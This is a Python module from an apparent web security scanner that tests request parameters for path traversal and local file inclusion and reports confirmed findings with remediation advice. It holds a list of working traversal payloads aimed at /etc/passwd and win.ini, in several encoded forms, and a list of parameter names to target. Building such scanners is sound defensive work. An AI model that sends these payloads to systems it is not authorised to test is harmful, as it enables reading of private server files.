"""Path traversal / Local File Inclusion detection via file-content signatures."""

from __future__ import annotations

from ..core.findings import Confidence, Finding, Severity
from ..core.session import ScanContext
from ..core.target import InjectionPoint
from ..payloads.signatures import match_lfi
from .base import BaseModule, register

REFERENCES = [
    "https://owasp.org/www-community/attacks/Path_Traversal",
    "https://cwe.mitre.org/data/definitions/22.html",
]
REMEDIATION = (
    "Resolve the canonical path and verify it stays within an allowed base directory. "
    "Prefer opaque identifiers mapped server-side over user-supplied file names; reject "
    "path separators and encoded traversal sequences."
)

PAYLOADS = [
    "../../../../../../../../etc/passwd",
    "../../../../../../../../etc/passwd%00",
    "....//....//....//....//....//etc/passwd",
    "..%2f..%2f..%2f..%2f..%2f..%2fetc%2fpasswd",
    "%2e%2e%2f%2e%2e%2f%2e%2e%2f%2e%2e%2fetc%2fpasswd",
    "..%252f..%252f..%252fetc%252fpasswd",
    "/etc/passwd",
    "file:///etc/passwd",
    "..\\..\\..\\..\\..\\..\\windows\\win.ini",
    "..%5c..%5c..%5c..%5cwindows%5cwin.ini",
    "../../../../../../../../windows/win.ini",
]

# Params frequently used to reference files (used to prioritise effort).
LIKELY_PARAMS = {
    "file", "filename", "path", "page", "doc", "document", "template", "include",
    "inc", "load", "read", "view", "download", "dir", "folder", "name", "item",
    "pdf", "img", "image", "style", "lang", "locale", "conf", "config", "log",
}


@register
class PathTraversal(BaseModule):
    name = "path-traversal"
    title = "Path Traversal / LFI"

    async def check_point(self, ctx: ScanContext, point: InjectionPoint) -> None:
        likely = point.param.lower() in LIKELY_PARAMS
        # Always try a small core set; expand only for likely params.
        payloads = PAYLOADS if likely else PAYLOADS[:4] + PAYLOADS[6:9]

        # Baseline to avoid reporting signatures already present on the page.
        base = await self._send(ctx, point, point.original_value or "index")
        if base.ok and match_lfi(base.text):
            return

        for payload in payloads:
            resp = await self._send(ctx, point, payload)
            if not resp.ok:
                continue
            hit = match_lfi(resp.text)
            if hit:
                ctx.add_finding(
                    Finding(
                        module=self.name,
                        name="Path traversal / Local File Inclusion",
                        severity=Severity.HIGH,
                        confidence=Confidence.CONFIRMED,
                        url=point.base_url,
                        parameter=point.param,
                        method=point.method,
                        payload=payload,
                        evidence=hit[:200],
                        description=(
                            f"Parameter {point.param!r} allowed reading a local system file; "
                            f"the response contained a known file signature ({hit[:40]!r})."
                        ),
                        remediation=REMEDIATION,
                        references=REFERENCES,
                    )
                )
                return

    async def _send(self, ctx, point, value):
        url, params, data = point.mutate(value)
        return await ctx.client.request(
            point.method, url, params=params or None, data=data or None
        )
